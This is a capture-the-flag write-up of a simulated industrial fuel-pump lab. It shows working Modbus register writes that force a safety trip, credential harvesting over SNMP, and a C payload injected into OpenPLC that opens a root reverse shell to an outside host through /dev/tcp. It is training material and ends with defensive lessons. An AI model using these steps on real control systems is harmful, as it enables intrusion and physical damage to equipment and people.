---
title: "Nemesis — Hack The Box Writeup"
description: "OT fuel-pad compromise on Nemesis: a Modbus register overflow triggers an SNMP-leaked SSH credential, then OpenPLC hardware-layer C injection runs code as root."
category: "HTB Writeup"
tags: [hackthebox, ot, ics, modbus, openplc]
date: 2026-07-23
published: true
status: archive
---

**Difficulty:** Medium  
**OS:** Linux (Ubuntu 22.04)  
**IP:** 10.129.250.139 / 10.129.14.53  
**Date:** 2026-07-23  
**Document:** D26.101.11  
**Author:** kavigihan

---

## Summary

Nemesis simulates an OT fuel-pad environment. Assumed-breach credentials grant access to a CCTV portal monitoring a fuel pump. Modbus/TCP (port 502) allows direct manipulation of pump registers: setting the flow setpoint (HR10) above the trip limit (HR20) triggers a safety trip and explosion, taking the FUEL 01 camera offline. This triggers an SNMP-visible automation containing plaintext SSH credentials for `deploysvcglobal`. SSH access yields the user flag. OpenPLC runs on localhost:8888 (proxied via nginx on port 80 with ACLs restricting sensitive endpoints to 127.0.0.1). SSH port-forwarding exposes the OpenPLC web interface, where the Hardware Layer Code Box accepts custom C code compiled into the runtime. Injecting a reverse shell in `initCustomLayer()` and restarting the PLC via the web interface executes code as `root` (the OpenPLC process runs as root via systemd).

---

## Enumeration

### Port Scan
```bash
nmap -sC -sV -p- --min-rate=400 10.129.250.139
```
| Port | Service | Version |
|------|---------|---------|
| 22   | SSH     | OpenSSH 8.9p1 Ubuntu |
| 80   | HTTP    | nginx 1.18.0 (OpenPLC backend on 8888) |
| 161  | SNMP    | UDP (public community) |
| 502  | Modbus  | TCP (no auth) |
| 8080 | HTTP    | Werkzeug 2.0.2 (CCTV portal) |
| 20000| DNP3    | TCP |
| 44818| EtherNet/IP| TCP |

### CCTV Portal (Port 8080)
- Credentials: `viewer : <redacted>`
- Two feeds: **SITE 01** and **FUEL 01**
- FUEL 01 shows: `Flow`, `Setpoint` — maps to Modbus registers

### OpenPLC (Port 80 → 8888)
- Default creds: `openplc : openplc`
- Running program: **Fuel Pump Pad 01**
- `/monitoring` reveals register map:
  | Point Name | Type | Location |
  |------------|------|----------|
  | fuel_flow_setpoint | INT | %MW10 (HR10) |
  | fuel_flow_live | INT | %MW11 (HR11) |
  | tank_level | INT | %MW12 (HR12) |
  | trip_limit | INT | %MW20 (HR20) |
  | pump_run | BOOL | %QX0.0 (Coil 0) |
  | fire_trip | BOOL | %QX0.5 (Coil 5) |

---

## Foothold — Modbus Pump Overflow

### Read Registers
```python
from pymodbus.client import ModbusTcpClient
c = ModbusTcpClient("10.129.250.139", port=502)
c.connect()
print("HR10 (setpoint):", c.read_holding_registers(10, 1, device_id=1).registers[0])  # 820
print("HR20 (trip limit):", c.read_holding_registers(20, 1, device_id=1).registers[0]) # 850
print("Coil5 (fire_trip):", c.read_coils(5, 1, device_id=1).bits[0])                   # False
```

### Overflow Attack
```python
c.write_register(10, 1200, device_id=1)  # Set setpoint > trip limit
for i in range(20):
    time.sleep(1)
    flow = c.read_holding_registers(11, 1, device_id=1).registers[0]
    trip = c.read_coils(5, 1, device_id=1).bits[0]
    if trip: break  # Triggers at ~860
```
**Result:** Fire trip → explosion → FUEL 01 camera goes offline → "ModBase server notifying action deployed"

---

## Credential Access — SNMP Exfiltration

### SNMP Walk for Process Table
```bash
snmpwalk -v2c -c public 10.129.250.139 1.3.6.1.2.1.25.4.2.1.5
```
Reveals running process with plaintext credentials:
```
iso.3.6.1.2.1.25.4.2.1.5.5862 = STRING: "...sshpass -p <redacted> ssh ... deploysvcglobal@modbase.internal..."
```
**Credentials:** `deploysvcglobal : <redacted>`

### SSH Access
```bash
ssh deploysvcglobal@10.129.250.139
# Password: <redacted>
cat user.txt
```
**User flag:** `[REDACTED]`

---

## Privilege Escalation — OpenPLC Hardware Layer Code Injection

### Nginx ACL Bypass
```nginx
location ~ ^/(hardware|compile-program|start_plc|...)(/|$) {
    allow 127.0.0.1; deny all;
    proxy_pass http://openplc_backend;  # 127.0.0.1:8888
}
```
**Solution:** SSH port-forward
```bash
ssh -L 8888:127.0.0.1:8888 deploysvcglobal@10.129.250.139 -N
```

### OpenPLC Hardware Layer Code Box
- Accessible at `http://127.0.0.1:8888/hardware`
- Accepts custom C code compiled into runtime
- `initCustomLayer()` executes on PLC start
- OpenPLC process runs as **root** (systemd service)

### Payload
```c
#include "ladder.h"
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>

int ignored_bool_inputs[] = {-1};
int ignored_bool_outputs[] = {-1};
int ignored_int_inputs[] = {-1};
int ignored_int_outputs[] = {-1};

void initCustomLayer() {
    system("bash -c 'bash -i >& /dev/tcp/10.10.14.152/9090 0>&1 &'");
}
void updateCustomIn() {}
void updateCustomOut() {}
```

### Execution Flow
1. Submit payload via `/hardware` → redirects to `/compile-program`
2. Wait for "Compilation finished successfully!"
3. Start listener: `nc -lvnp 9090`
4. Click "Start PLC" on dashboard (or POST `/start_plc`)
5. Reverse shell connects as **root**

**Root flag:** `dbb706......` (32 hex chars, e.g., `dbb706...`)

---

## Flags
| Flag | Value |
|------|-------|
| User | `[REDACTED]` |
| Root | `dbb706...` (32 hex chars) |

---

## MITRE ATT&CK Mapping
| Tactic | Technique | ID |
|--------|-----------|----|
| Initial Access | Valid Accounts: Local Accounts | T1078.003 |
| Discovery | Network Service Discovery | T1046 |
| Credential Access | Unsecured Credentials | T1552 |
| Lateral Movement | Remote Services: SSH | T1021.004 |
| Execution | Command and Scripting Interpreter: Unix Shell | T1059.004 |
| Command & Control | Non-Application Layer Protocol | T1095 |

---

## Lessons Learned
1. **Segment OT networks** — Modbus/TCP should not be directly accessible.
2. **No plaintext credentials in automation** — SNMP process table exposed SSH passwords.
3. **Restrict engineering interfaces** — OpenPLC hardware layer allows arbitrary C execution as root.
4. **Validate at trust boundaries** — PLC web interface trusted local compilation without signature verification.
5. **Monitor for unsafe setpoint changes** — Modbus write to HR10 > HR20 should alert.